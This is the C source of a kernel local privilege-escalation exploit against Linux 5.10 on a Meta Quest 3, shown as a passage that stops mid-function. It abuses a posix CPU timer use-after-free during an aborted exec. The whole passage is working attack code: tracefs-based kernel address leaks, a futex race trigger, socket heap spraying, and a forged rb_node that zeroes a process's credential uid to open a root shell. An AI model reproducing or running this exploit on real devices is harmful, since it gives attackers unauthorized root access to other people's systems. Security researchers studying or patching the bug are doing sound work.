/*
 * SPDX-License-Identifier: MIT
 *
 * CVE-2026-98260 - posix cpu timers: unprivileged uid-0 shell
 * Port target : Meta Quest 3 (eureka), HorizonOS 2.10.0
 *               kernel 5.10.252-g6deb404545b9, Android 14, 6 CPUs
 *
 * The bug is the 5.10 begin_new_exec() ordering: after de_thread() the exec
 * can still abort at exec_mmap() (old_mm->core_state).  begin_new_exec()
 * then skips posix_cpu_timers_exit()/exit_itimers(), but do_exit()'s
 * exit_itimers() still frees every k_itimer.  posix_cpu_timer_del() cannot
 * find the task any more (it.cpu.pid still names the pre-de_thread tid), so
 * it never dequeues the armed per-thread timer and never notices.  The
 * queued rb_node now lives in a freed posix_timers_cache object.
 * release_task() -> __exit_signal() -> posix_cpu_timers_exit() walks that
 * stale timerqueue and rb_erase() writes through our forged node.
 *
 * This port modifies a real cred in place.  A child execs this binary and
 * blocks.  The parent then traces exactly one setuid(getuid()) in that
 * child; __sys_setuid() always calls prepare_creds() and commit_creds()
 * installs the result, so the single cred_jar allocation seen in the trace
 * is the live current->cred and its address is taken from the kmem event.
 * The exec-abort victim is a second process whose
 * CLOCK_THREAD_CPUTIME_ID timer is armed and then freed while still
 * queued.  We reclaim its 8 KB slab with AF_UNIX socket sends carrying a
 * forged rb_node, then reap the victim.  rb_erase() runs
 *
 *     *(u64 *)(cred + 8) = 0        (uid and gid of the exec'd child)
 *
 * With cred->uid now zero the child calls setuid(0): the kernel accepts it
 * because kuid == old->uid, and sets euid/fsuid/suid to 0.  cred ==
 * real_cred stays true, the SELinux blob stays valid, and execve() of
 * /system/bin/sh copies the cred through the normal commit_creds path.
 * The resulting task is uid 0 inside u:r:shell:s0 with the exec capability
 * fixup (bounding set only); it owns root files by DAC but has no
 * CAP_DAC_OVERRIDE.  It is not unrestricted system root.
 *
 * The abort is made reliable on 5.10 by a 2048-entry robust futex list:
 * exec_mm_release() -> futex_exec_release() -> exit_robust_list() walks it
 * between de_thread() and exec_mmap()'s core_state check, which gives a
 * CLONE_VM sibling that faults on the shared mm time to run
 * do_coredump()/coredump_wait() and set core_state.  5.10 has no
 * mmap_read_lock_killable() here, so the 6.12 mprotect-locker trick alone
 * does not work; the robust list supplies the delay.
 *
 * Modes:
 *   shell   interactive root shell
 *   verify  default; zero uid, setuid(0), print id and SELinux context
 *   leak    leak and print the target cred address, do not plant
 *   ids     probe trace event ids and identify the timer/cred slabs
 *
 * Build (API 34; API 21 fails TLS alignment for -static):
 *   aarch64-linux-android34-clang -static -O2 -Wall -pthread \
 *       -o timer timer_clean.c
 *
 * On any unverified state the process parks without reaping.  A failed
 * plant leaves a zombie behind; never reap it after the timer was armed.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <stddef.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/types.h>

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
#define VICTIM_IDX 2048
#define PREFILL_TIMERS 4096
#define SOCKBUF 8192
#define SPRAY_SOCKS 2048
#define SPRAY_THREADS 4
#define ROBUST_ENTRIES 2048
#define HELPER_STACK (1 << 20)
#define PAGE 4096UL

/* kmem_cache_alloc(..., bytes_req, bytes_alloc) observed on this build. */
#define TIMER_ALLOC 0x108ULL
#define CRED_REQ    0xa8ULL
#define CRED_ALLOC  0xc0ULL
/* struct k_itimer.it.cpu.node offset inside the 0x108-byte object. */
#define NODE_OFF    0x78ULL
/* struct cred: atomic_long_t usage at +0, kuid_t uid at +8, kgid_t gid +12. */
#define CRED_UID_OFF 8ULL

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

struct ev {
    unsigned type;
    int pid;
    unsigned long long site, ptr, req, alloc;
    unsigned long long pfn;
    unsigned order;
    unsigned gfp;
    unsigned long long tstamp;
};

struct child_report {
    int magic;
    int uid, euid;
    int setuid_ret, setuid_errno;
    int ruid, reuid, rsuid;
};

static _Atomic int g_exec_tid, g_target_tgid;
static _Atomic int g_burst, g_stop_spray;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base;
static unsigned g_timer_low21;
static unsigned g_cred_low21;
static int g_held;

static unsigned g_ev_kmem_alloc, g_ev_page_alloc, g_ev_page_free;

static void logf(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    fflush(stdout);
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    int r;

    if (fd < 0)
        return -1;
    r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}

static void pin(int cpu)
{
    cpu_set_t set;

    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}

static unsigned u32(const unsigned char *b, size_t o)
{
    unsigned v;

    memcpy(&v, b + o, 4);
    return v;
}

static unsigned long long u64(const unsigned char *b, size_t o)
{
    unsigned long long v;

    memcpy(&v, b + o, 8);
    return v;
}

static long now_ms(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void park_forever(const char *why)
{
    logf("PARKED=1\n");
    logf("[!] %s -- parking without reap (zombie held)\n", why);
    fflush(stdout);
    for (;;)
        pause();
}

/* ------------------------------------------------------------------ */
/* trace plumbing                                                      */
/* ------------------------------------------------------------------ */

static void trig(const char *cmd)
{
    wr(TR "/events/kmem/rss_stat/trigger", cmd);
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    int fd;

    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}

static void reset_trace(void)
{
    int fd = open(TR "/trace", O_WRONLY | O_TRUNC);

    if (fd >= 0)
        close(fd);
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
}

static void trace_start(void)
{
    wr(TR "/tracing_on", "0");
    reset_trace();
    wr(TR "/tracing_on", "1");
}

static void trace_stop(void)
{
    wr(TR "/tracing_on", "0");
}

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    int fd;

    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap) {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

/*
 * Parse ftrace ring pages.  Header: commit at +8, entries at +16.
 * Each entry begins with a 4-byte type_len header (tl = low 5 bits).
 * For 5.10 kmem_cache_alloc the payload is:
 *   +0 type/flags/preempt/pid, +8 call_site, +16 ptr, +24 bytes_req,
 *   +32 bytes_alloc, +40 gfp
 * For mm_page_alloc/mm_page_free:
 *   +0 type..., +8 pfn, +16 order (u32), +20 gfp (u32), +24 migratetype.
 */
static int parse_events(const unsigned char *b, size_t n, struct ev *out, int max)
{
    int cnt = 0;

    for (size_t base = 0; base + PAGE <= n; base += PAGE) {
        unsigned long long commit = u64(b, base + 8);
        unsigned long long ts = u64(b, base);
        size_t o = base + 16, end = base + 16 + commit;

        if (end > base + PAGE)
            end = base + PAGE;
        while (o + 4 <= end) {
            unsigned hdr = u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;

            if (tl == 29) {
                if (!td)
                    break;
                total = 4 + u32(b, o + 4);
                ts += ((unsigned long long)u32(b, o + 4) << 27) | td;
            } else if (tl == 30) {
                total = 8;
                ts = ((unsigned long long)u32(b, o + 4) << 27) | td;
            } else if (tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + u32(b, o + 4);
                data = 1;
                ts += td;
            } else {
                total = 4 + tl * 4;
                data = 1;
                ts += td;
            }
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 28 <= end && cnt < max) {
                unsigned type = u32(b, p) & 0xffff;

                if (type == g_ev_kmem_alloc) {
                    struct ev *e = &out[cnt++];

                    e->type = type;
                    e->tstamp = ts;
                    memcpy(&e->pid, b + p + 4, 4);
                    e->site = u64(b, p + 8);
                    e->ptr = u64(b, p + 16);
                    e->req = u64(b, p + 24);
                    e->alloc = u64(b, p + 32);
                } else if (type == g_ev_page_alloc || type == g_ev_page_free) {
                    struct ev *e = &out[cnt++];

                    e->type = type;
                    e->tstamp = ts;
                    memcpy(&e->pid, b + p + 4, 4);
                    e->pfn = u64(b, p + 8);
                    e->order = u32(b, p + 16);
                    e->gfp = u32(b, p + 20);
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return cnt;
}

/*
 * enable_event/disable_event triggers force the event on/off; a leading '!'
 * only removes the trigger text, it does not undo the forced state.  So each
 * transition first removes the opposite trigger, then installs its own.
 */
static void set_event(const char *name, int on)
{
    char cmd[128];

    snprintf(cmd, sizeof(cmd), "!%s_event:kmem:%s\n",
             on ? "disable" : "enable", name);
    trig(cmd);
    snprintf(cmd, sizeof(cmd), "%s_event:kmem:%s\n",
             on ? "enable" : "disable", name);
    trig(cmd);
}

static void enable_exploit_events(void)
{
    set_event("kmem_cache_alloc", 1);
    set_event("mm_page_alloc", 1);
    set_event("mm_page_free", 1);
}

static void gen_timers(void)
{
    struct sigevent ev;

    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < 32; i++) {
        timer_t t;

        if (timer_create(CLOCK_MONOTONIC, &ev, &t) == 0)
            timer_delete(t);
    }
}

static void gen_pages(void)
{
    size_t len = 16UL << 20;
    unsigned char *p = mmap(NULL, len, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < len; i += PAGE)
        p[i] = 1;
    munmap(p, len);
}

/*
 * Event ids are per-boot and the tracefs id/format files are unreadable, so
 * infer them from the payload.  Entry sizes observed on 5.10 (ring header
 * included, 8-byte aligned): kmem_cache_alloc 52, mm_page_alloc 36,
 * mm_page_free 28.
 */
#define SZ_KMEM_ALLOC 52u
#define SZ_PAGE_ALLOC 36u
#define SZ_PAGE_FREE  28u

struct type_stat {
    unsigned type;
    int count;
    unsigned total;
};

static int collect_types(const unsigned char *b, size_t n,
                         struct type_stat *st, int max)
{
    int cnt = 0;

    for (size_t base = 0; base + PAGE <= n; base += PAGE) {
        unsigned long long commit = u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;

        if (end > base + PAGE)
            end = base + PAGE;
        while (o + 4 <= end) {
            unsigned hdr = u32(b, o), tl = hdr & 31;
            size_t total;
            int data = 0;

            if (tl == 29) {
                if (!(hdr >> 5))
                    break;
                total = 4 + u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + u32(b, o + 4);
            } else {
                total = 4 + tl * 4;
                data = 1;
            }
            if (total < 4)
                break;
            if (data && o + 4 + 4 <= end) {
                unsigned type = u32(b, o + 4) & 0xffff;
                int i;

                for (i = 0; i < cnt; i++)
                    if (st[i].type == type) {
                        st[i].count++;
                        break;
                    }
                if (i == cnt && cnt < max) {
                    st[cnt].type = type;
                    st[cnt].count = 1;
                    st[cnt].total = (unsigned)total;
                    cnt++;
                }
            }
            o += total;
        }
    }
    return cnt;
}

static unsigned find_timer_type(const unsigned char *b, size_t n)
{
    unsigned t[16];
    int c[16], nt = 0;
    unsigned best = 0;
    int bc = 0;

    for (size_t base = 0; base + PAGE <= n; base += PAGE) {
        unsigned long long commit = u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;

        if (end > base + PAGE)
            end = base + PAGE;
        while (o + 4 <= end) {
            unsigned hdr = u32(b, o), tl = hdr & 31;
            size_t total;

            if (tl == 29) {
                if (!(hdr >> 5))
                    break;
                total = 4 + u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + u32(b, o + 4);
            } else {
                total = 4 + tl * 4;
            }
            if (total < 4)
                break;
            if (tl >= 1 && tl <= 28 && total == SZ_KMEM_ALLOC &&
                o + 44 <= end) {
                size_t p = o + 4;

                if (u64(b, p + 24) == TIMER_ALLOC &&
                    u64(b, p + 32) == TIMER_ALLOC) {
                    unsigned type = u32(b, p) & 0xffff;
                    int i;

                    for (i = 0; i < nt; i++)
                        if (t[i] == type) {
                            c[i]++;
                            break;
                        }
                    if (i == nt && nt < 16) {
                        t[nt] = type;
                        c[nt] = 1;
                        nt++;
                    }
                }
            }
            o += total;
        }
    }
    for (int i = 0; i < nt; i++)
        if (c[i] > bc) {
            bc = c[i];
            best = t[i];
        }
    logf("[ids] timer event candidate=%u count=%d\n", best, bc);
    return bc >= 4 ? best : 0;
}

static unsigned find_page_type(const unsigned char *b, size_t n, unsigned want)
{
    struct type_stat st[64];
    int cnt = collect_types(b, n, st, 64);
    unsigned best = 0;
    int bc = 0;

    for (int i = 0; i < cnt; i++)
        if (st[i].total == want && st[i].count > bc) {
            bc = st[i].count;
            best = st[i].type;
        }
    logf("[ids] size=%u -> type=%u count=%d\n", want, best, bc);
    return bc >= 8 ? best : 0;
}

static int discover_event_ids(void)
{
    unsigned char *buf = malloc(16UL << 20);
    long n;

    if (!buf)
        return -1;

    /* Best effort: silence the high-frequency caches we do not use. */
    set_event("kmalloc", 0);
    set_event("kmalloc_node", 0);
    set_event("kmem_cache_free", 0);
    enable_exploit_events();

    trace_start();
    gen_timers();
    usleep(20000);
    trace_stop();
    n = read_cpu(g_cpu, buf, 16UL << 20);
    g_ev_kmem_alloc = n > 0 ? find_timer_type(buf, (size_t)n) : 0;

    trace_start();
    gen_pages();
    usleep(20000);
    trace_stop();
    n = read_cpu(g_cpu, buf, 16UL << 20);
    g_ev_page_alloc = n > 0 ? find_page_type(buf, (size_t)n, SZ_PAGE_ALLOC) : 0;
    g_ev_page_free = n > 0 ? find_page_type(buf, (size_t)n, SZ_PAGE_FREE) : 0;

    free(buf);
    if (!g_ev_kmem_alloc || !g_ev_page_alloc || !g_ev_page_free ||
        g_ev_page_alloc == g_ev_page_free) {
        logf("[-] event id discovery failed (kmem=%u alloc=%u free=%u)\n",
             g_ev_kmem_alloc, g_ev_page_alloc, g_ev_page_free);
        return -1;
    }
    logf("[ids] kmem_alloc=%u page_alloc=%u page_free=%u\n",
         g_ev_kmem_alloc, g_ev_page_alloc, g_ev_page_free);
    return 0;
}

/* ------------------------------------------------------------------ */
/* base calibration                                                    */
/* ------------------------------------------------------------------ */

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

/*
 * Create SIGEV_NONE timers and pair each posix_timers_cache slab with the
 * recent order-1 page allocations.  A slab's own creating page alloc is still
 * in the rolling window, so slab_vaddr - (pfn << 12) equals the linear-map
 * base for most objects; unrelated pairs scatter.  This is the reference
 * algorithm, which measured 838 true hits versus 31 for the runner-up.
 */
#define RECENT_PFNS 64
#define BASE_BUCKETS 1024

static unsigned long long calib_pass(int nt, unsigned char *raw,
                                     struct ev *evs, int *outc)
{
    unsigned long long recent[RECENT_PFNS];
    unsigned long long hist[BASE_BUCKETS];
    int hcnt[BASE_BUCKETS];
    int rn = 0, hc = 0, made = 0;
    unsigned long long unit_site = 0;
    long n;
    int c;

    memset(hcnt, 0, sizeof(hcnt));
    trace_start();
    for (int i = 0; i < nt; i++) {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    c = n > 0 ? parse_events(raw, (size_t)n, evs, 300000) : 0;

    for (int i = 0; i < c; i++) {
        if (evs[i].type == g_ev_page_alloc && evs[i].order == 1) {
            if (rn < RECENT_PFNS) {
                recent[rn++] = evs[i].pfn;
            } else {
                memmove(recent, recent + 1,
                        (RECENT_PFNS - 1) * sizeof(recent[0]));
                recent[RECENT_PFNS - 1] = evs[i].pfn;
            }
            continue;
        }
        if (evs[i].type != g_ev_kmem_alloc)
            continue;
        if (evs[i].pid != (int)getpid())
            continue;
        if (evs[i].req != TIMER_ALLOC || evs[i].alloc != TIMER_ALLOC)
            continue;
        if (!unit_site)
            unit_site = evs[i].site;
        else if ((evs[i].site & 0x1fffff) !=
                 (unit_site & 0x1fffff))
            continue;
        {
            unsigned long long slab = evs[i].ptr & ~0x1fffULL;

            for (int j = 0; j < rn; j++) {
                unsigned long long base = slab - (recent[j] << 12);
                int k;

                for (k = 0; k < hc; k++)
                    if (hist[k] == base) {
                        hcnt[k]++;
                        break;
                    }
                if (k == hc && hc < BASE_BUCKETS) {
                    hist[hc] = base;
                    hcnt[hc] = 1;
                    hc++;
                }
            }
        }
    }

    unsigned long long best = 0;
    int bestc = 0;

    for (int k = 0; k < hc; k++)
        if (hcnt[k] > bestc) {
            bestc = hcnt[k];
            best = hist[k];
        }
    if (unit_site)
        g_timer_low21 = (unsigned)(unit_site & 0x1fffff);
    logf("[base] pass nt=%d made=%d best=%#llx count=%d low21=%#x\n",
         nt, made, best, bestc, g_timer_low21);
    *outc = bestc;
    return best;
}

static unsigned long long calibrate_base(unsigned char *raw, struct ev *evs)
{
    int bc = 0;
    unsigned long long best = calib_pass(512, raw, evs, &bc);
    unsigned long long b2;
    int bc2 = 0;

    if (bc >= 64)
        return best;
    b2 = calib_pass(1536, raw, evs, &bc2);
    if (bc2 > bc) {
        best = b2;
        bc = bc2;
    }
    return bc >= 32 ? best : 0;
}

/* ------------------------------------------------------------------ */
/* robust-list abort trigger                                           */
/* ------------------------------------------------------------------ */

struct rlist {
    struct rlist *next;
    uint32_t futex;
} __attribute__((aligned(16)));
struct rhead {
    struct rlist *next;
    long futex_offset;
    struct rlist *pending;
};
static struct rlist g_rent[ROBUST_ENTRIES];
static struct rhead g_rhead;

static void robust_setup(void)
{
    for (int i = 0; i < ROBUST_ENTRIES; i++) {
        g_rent[i].next = (i + 1 < ROBUST_ENTRIES)
                             ? &g_rent[i + 1]
                             : (struct rlist *)&g_rhead.next;
        g_rent[i].futex = (uint32_t)atomic_load(&g_target_tgid);
    }
    g_rhead.next = &g_rent[0];
    g_rhead.futex_offset = (long)offsetof(struct rlist, futex);
    g_rhead.pending = NULL;
}

static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);

    if (p < 0)
        munmap(st, HELPER_STACK);
    return p;
}

static int coredump_fn(void *x)
{
    int tid, tgid;

    (void)x;
    pin(0);
    while (!(tid = atomic_load(&g_exec_tid)))
        sched_yield();
    tgid = atomic_load(&g_target_tgid);
    for (;;) {
        long r = syscall(SYS_tgkill, tgid, tid, 0);

        if (r < 0 && errno == ESRCH)
            break;
        sched_yield();
    }
    /* Fatal fault on the shared mm: coredump_wait() sets core_state and
     * zaps every task still using this mm. */
    *(volatile int *)(uintptr_t)0 = 1;
    for (;;)
        pause();
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = { (char *)"", NULL };
    char *const envp[] = { NULL };

    (void)x;
    pin(g_cpu);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    syscall(SYS_set_robust_list, &g_rhead, sizeof(g_rhead));

    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1)
        _exit(117);
    if (read(g_ack_r, &ack, 1) != 1)
        _exit(118);

    for (int i = 0; i < NTIMERS; i++) {
        timer_t t;
        struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;

        if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &t))
            _exit(120);
        if (i == VICTIM_IDX && timer_settime(t, 0, &dormant, NULL))
            _exit(121);
    }
    {
        int tid = (int)syscall(SYS_gettid);

        atomic_store(&g_exec_tid, tid);
        if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid))
            _exit(122);
    }
    /* Give the CLONE_VM sibling time to start polling for ESRCH. */
    for (volatile unsigned long i = 0; i < 2000000UL; i++)
        __asm__ volatile("" ::: "memory");
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    struct rlimit rl = { 0, 0 };

    atomic_store(&g_target_tgid, (int)getpid());
    pin(g_cpu);
    setrlimit(RLIMIT_CORE, &rl);
    robust_setup();
    if (spawn_vm_helper(coredump_fn) < 0)
        _exit(112);
    sigemptyset(&set);
    sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL))
        _exit(114);
    for (;;)
        sched_yield();
}

/* ------------------------------------------------------------------ */
/* spray + plant                                                       */
/* ------------------------------------------------------------------ */

static int g_pool[SPRAY_SOCKS][2];
static int g_pool_n;
static int g_rawfd[8] = { -1, -1, -1, -1, -1, -1, -1, -1 };

struct spray_arg {
    unsigned char *payload;
    int sock_first, sock_count, cpu;
};

static void ensure_pool(void)
{
    int snd = 16 << 20;

    if (g_pool_n)
        return;
    for (int i = 0; i < SPRAY_SOCKS; i++) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
            break;
        setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        g_pool_n++;
    }
    if (!g_pool_n)
        park_forever("no spray sockets");
    logf("[spray] sockets=%d\n", g_pool_n);
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++) {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap) {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    pin(a->cpu);
    while (!atomic_load(&g_burst))
        sched_yield();
    while (!atomic_load(&g_stop_spray) && w < 8000) {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    return NULL;
}

static void build_zero(unsigned char *buf, size_t off, unsigned long long target)
{
    memset(buf, 0, SOCKBUF);
    /*
     * The forged timerqueue node lives at the stale node offset.  With
     * rb_left = target and rb_right = NULL, rb_erase()'s left-only case
     * performs a NULL write at target + offsetof(rb_node, rb_right).  We
     * pass the cred base so the write lands on cred->uid (cred + 8).
     */
    *(unsigned long long *)(buf + off + 0x10) = target;
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    struct timespec pause = { .tv_nsec = 10000000 };

    for (int i = 0; i < 800; i++) {
        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid)
            return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static int read_comm(pid_t pid, char *buf, size_t n)
{
    char path[64];
    int fd;
    ssize_t r;

    snprintf(path, sizeof(path), "/proc/%d/comm", (int)pid);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    r = read(fd, buf, n - 1);
    close(fd);
    if (r < 0)
        return -1;
    buf[r] = 0;
    buf[strcspn(buf, "\n")] = 0;
    return 0;
}

static void prefill_timers(int n)
{
    struct sigevent ev;
    static timer_t *pool;

    pool = calloc((size_t)n, sizeof(*pool));
    if (!pool)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &pool[i]))
            break;
}

struct plant_res {
    unsigned long long V, A, slab_pfn;
    int ok;
};

/*
 * Fork a victim.  The exec thread arms one per-thread CPU timer, then execs.
 * A sibling faults on the shared mm; the robust-list walk keeps the exec
 * thread between de_thread() and exec_mmap() long enough for core_state to
 * be set, so exec_mmap() returns -EINTR and the timer is freed while still
 * queued.  The 8 KB slab is then reclaimed by an 8192-byte socket buffer
 * whose bytes at the stale node offset form a forged rb_node.
 */
static void run_plant(unsigned long long target, int tag,
                      struct plant_res *res, unsigned char *raw, struct ev *evs)
{
    int ready_p[2], ack_p[2], tid_p[2];
    pid_t T;
    char ch;
    int etid = 0;

    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p)) {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    T = fork();
    if (T < 0) {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T == 0) {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);

    if (read(ready_p[0], &ch, 1) != 1) {
        logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] exec tid not received\n");

    siginfo_t si;

    if (wait_zombie(T, &si)) {
        logf("[-] plant%d no zombie; killing and reaping\n", tag);
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }

    char comm[64] = "?";
    read_comm(T, comm, sizeof(comm));

    long n = read_cpu(g_cpu, raw, 48u << 20);
    int c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
    unsigned long long V = 0;
    int nrec = 0;

    for (int i = 0; i < c; i++) {
        if (evs[i].type != g_ev_kmem_alloc)
            continue;
        if (evs[i].pid != etid)
            continue;
        if (evs[i].req != TIMER_ALLOC || evs[i].alloc != TIMER_ALLOC)
            continue;
        if (g_timer_low21 && (evs[i].site & 0x1fffff) != g_timer_low21)
            continue;
        if (nrec == VICTIM_IDX)
            V = evs[i].ptr;
        nrec++;
    }
    logf("[+] plant%d pid=%d etid=%d comm=%s status=%d recs=%d\n",
         tag, T, etid, comm, si.si_status, nrec);

    if (strcmp(comm, "yexec") != 0) {
        /* Exec completed; the timer cleanup path was the normal one. */
        trace_stop();
        logf("[-] plant%d exec succeeded on this attempt; reaping\n", tag);
        waitpid(T, NULL, 0);
        return;
    }
    if (!V || nrec <= VICTIM_IDX) {
        trace_stop();
        logf("[-] plant%d victim timer not captured; holding zombie\n", tag);
        g_held++;
        return;
    }

    unsigned long long pfn = (V - g_base) >> 12;
    unsigned long long slab_pfn = pfn & ~1ULL;
    int free_seen = 0;

    for (int i = 0; i < c; i++)
        if (evs[i].type == g_ev_page_free && evs[i].order == 1 &&
            evs[i].pfn == slab_pfn)
            free_seen = 1;
    logf("[+] plant%d V=%#llx node=%#llx pfn=%#llx slab=%#llx free_seen=%d\n",
         tag, V, V + NODE_OFF, pfn, slab_pfn, free_seen);

    ensure_pool();
    ensure_raw();
    atomic_store(&g_burst, 0);
    atomic_store(&g_stop_spray, 0);

    long t0 = now_ms();
    while (!free_seen && now_ms() - t0 < 15000) {
        for (int cpu = 0; cpu < 8 && !free_seen; cpu++) {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
            int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

            for (int j = 0; j < k; j++)
                if (evs[j].type == g_ev_page_free && evs[j].order == 1 &&
                    evs[j].pfn == slab_pfn)
                    free_seen = 1;
        }
        if (!free_seen)
            usleep(1000);
    }
    logf("[+] plant%d free_seen=%d after %ldms\n", tag, free_seen, now_ms() - t0);
    if (!free_seen) {
        trace_stop();
        logf("[-] plant%d victim slab not freed; holding zombie\n", tag);
        g_held++;
        return;
    }

    size_t off = (size_t)((V & 0x1fff) + NODE_OFF);
    unsigned char *payload = malloc(SOCKBUF);

    if (!payload)
        park_forever("payload alloc failed");
    build_zero(payload, off, target);

    atomic_store(&g_burst, 1);
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
